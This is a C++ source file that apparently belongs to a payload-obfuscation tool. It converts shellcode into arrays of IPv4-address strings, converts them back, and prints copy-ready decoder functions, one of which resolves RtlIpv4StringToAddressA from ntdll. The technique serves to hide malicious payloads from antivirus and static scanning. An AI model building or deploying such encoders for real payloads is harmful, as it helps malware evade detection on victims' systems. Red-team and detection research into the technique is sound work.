#include "IpV4Obfuscation.h"

void IPv4Obfuscation::GenerateIpv4(
	IN  unsigned char *bytes,
	OUT unsigned char *outIp)
{
	size_t position = 0;
	for (size_t i = 0 ; i < Constant::IPV4; ++i)
	{
		
		unsigned char byte = bytes[i];
		if (i > 0) outIp[position++] = '.';
		if (byte >= 100)
		{
			outIp[position++] = static_cast<unsigned char>('0' +  byte / 100);
			outIp[position++] = static_cast<unsigned char>('0' + (byte /  10) % 10);
			outIp[position++] = static_cast<unsigned char>('0' +  byte		  % 10);
		}
		else if (byte >= 10)
		{
			outIp[position++] = static_cast<unsigned char>('0' + (byte / 10) % 10);
			outIp[position++] = static_cast<unsigned char>('0' +  byte		 % 10);
		}
		else
		{
			outIp[position++] = static_cast<unsigned char>('0' + byte);
		}
	}
	outIp[position] = '\0';
}

void IPv4Obfuscation::RevertToShell(
	IN  unsigned char *inIp,
	OUT unsigned char *outBytes)
{
	constexpr  unsigned char zeroAscii = { 48 };	// 0 ascii
	unsigned  char currentValue		   = { 0 };		// one byte number 
	size_t byteIndex				   = { 0 };		// index of byte 
	
	for (size_t i = 0 ; i < Constant::IPV4_ARRAY_CAPACITY ; ++i)
	{

		char c = inIp[i];
		if (c == 0 || c =='.')
		{
			outBytes[byteIndex++] = currentValue;
			currentValue = 0;

			if (c == '\0' || byteIndex == 4) break;
		}
		else 
		{
			currentValue = static_cast<unsigned char>(currentValue * 10 + (c - zeroAscii));
		}

	}
}



void IPv4Obfuscation::PrintEncryptionInstructions()
{
	printf(R"(
[i] IPv4 Obfuscation - Usage Instructions: 
[i] Copy the generated IPv4 array (const char ips[N][16]) into your project.
[i] Copy ONE of the decryption methods below:
         Method 1: IPv4ToBytes()            -> Pure manual parsing, zero API calls.
         Method 2: RevertToBytesViaWinApi() -> Uses RtlIpv4StringToAddressA (ntdll.dll).
[i]  Allocate an output buffer of at least (ip_count * 4) bytes.
[i] Call the chosen function and check the returned bool + out_len.
[i] Note: If the original payload size was not a multiple of 4, trailing
      padding bytes were added to complete the last IPv4 address.

)");
}

void IPv4Obfuscation::PrintDecryptionCode()
{
	printf(R"(
#include <windows.h>
#include <stdint.h>

// Method 1: Manual IPv4 to Bytes
static bool IPv4ToBytes(
    const char (*in_ips)[16],
    size_t     in_ip_count,
    uint8_t*   out_bytes,
    size_t     out_max_len,
    size_t*    out_len
) {
    if (!in_ips || !out_bytes || !out_len || in_ip_count == 0) return false;

    size_t required = in_ip_count * 4;
    if (out_max_len < required) return false;

    for (size_t i = 0; i < in_ip_count; ++i) {
        uint32_t val = 0;
        int octet = 0;
        bool has_digit = false;

        for (const char* p = in_ips[i]; ; ++p) {
            char c = *p;
            if (c >= '0' && c <= '9') {
                val = val * 10 + (uint32_t)(c - '0');
                if (val > 255) return false;
                has_digit = true;
            } else if (c == '.' || c == '\0') {
                if (!has_digit || octet >= 4) return false;
                out_bytes[(i * 4) + octet++] = (uint8_t)val;
                val = 0;
                has_digit = false;

                if (c == '\0') {
                    if (octet != 4) return false;
                    break;
                }
            } else {
                return false;
            }
        }
    }

    *out_len = required;
    return true;
}

// Method 2: via WinAPI (ntdll.dll)
typedef LONG NTSTATUS;
typedef NTSTATUS(NTAPI* fnRtlIpv4StringToAddressA)(
    PCSTR S, BOOLEAN Strict, PCSTR* Terminator, PVOID Addr
);

static bool RevertToBytesViaWinApi(
    const char (*in_ips)[16],
    size_t     in_ip_count,
    uint8_t*   out_bytes,
    size_t     out_max_len,
    size_t*    out_len
) {
    if (!in_ips || !out_bytes || !out_len || in_ip_count == 0) return false;

    size_t required = in_ip_count * 4;
    if (out_max_len < required) return false;

    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (!hNtdll) return false;

    auto pRtlIpv4StringToAddressA = (fnRtlIpv4StringToAddressA)GetProcAddress(
        hNtdll, "RtlIpv4StringToAddressA"
    );
    if (!pRtlIpv4StringToAddressA) return false;

    PCSTR term = nullptr;
    for (size_t i = 0; i < in_ip_count; ++i) {
        if (pRtlIpv4StringToAddressA(in_ips[i], TRUE, &term, out_bytes + (i * 4)) != 0) {
            return false;
        }
    }

    *out_len = required;
    return true;
}
)");
}


void IPv4Obfuscation::DeleteAndZero()
{
}

bool IPv4Obfuscation::Transform(
	IN unsigned char* pShellcode,
	IN size_t sShellcodeSize,
	OUT ObfuscatedMatrix& matrix)
{
	unsigned char** ppMatrix     = { nullptr };
	unsigned char* pPaddedBuffer = { nullptr };
	size_t stringCapacity        = { Constant::IPV4_ARRAY_CAPACITY };
	size_t chunkSize			 = { 0 };
	size_t paddedSize			 = { 0 };
	size_t paddingSize		     = { 0 };

	if (!pShellcode || sShellcodeSize == 0) 
		return false;
	

	if(!_padder.PKCS7PadBuffer(pShellcode, sShellcodeSize)) 
		return false;
	
	paddedSize    = _padder.GetSize();
	chunkSize	  = _padder.GetSize() / Constant::IPV4;
	paddingSize   = _padder.GetPaddingSize();
	pPaddedBuffer = _padder.GetPaddedBuffer();
	
	matrix.SetChunkSize(chunkSize);
	matrix.SetStringSize(stringCapacity);
	matrix.SetPaddingSize(paddingSize);
	
	if (!matrix.AllocateMemory()) return false;

	ppMatrix = matrix.GetPayload();

	for (size_t i = { 0 }, j = { 0 }; i < paddedSize && j < chunkSize; i += 4, ++j)
	{
		
		GenerateIpv4(pPaddedBuffer + i, ppMatrix[j]);
	}

	return true;
}

bool IPv4Obfuscation::Reverse(
	IN ObfuscatedMatrix& matrix,
	IN unsigned char* shellCode,
	OUT size_t* initSize)
{
	size_t chunk			= matrix.GetChunkSize();
	size_t stringSize		= matrix.GetStringSize();
	size_t paddingSize		= matrix.GetPaddingSize();
	size_t arrayPaddedSize  = chunk * 4;
	size_t finalArraySize   = arrayPaddedSize - paddingSize;


	unsigned char** m  = matrix.GetPayload();
	if (!shellCode && !initSize) return false;
	if(chunk   == 0     ||
	   stringSize  == 0 ||
	   paddingSize == 0 ||
	   !m)
	return false;

	for(size_t i = 0, j=0 ; i < chunk && j < arrayPaddedSize ; ++i, j+=4)
	{
		RevertToShell(m[i], (shellCode + j));
	}
	for(size_t i = finalArraySize ; i< arrayPaddedSize ; ++i )
	{
		shellCode[i] = '\0';
	}
	*initSize = finalArraySize;
	return true;
}



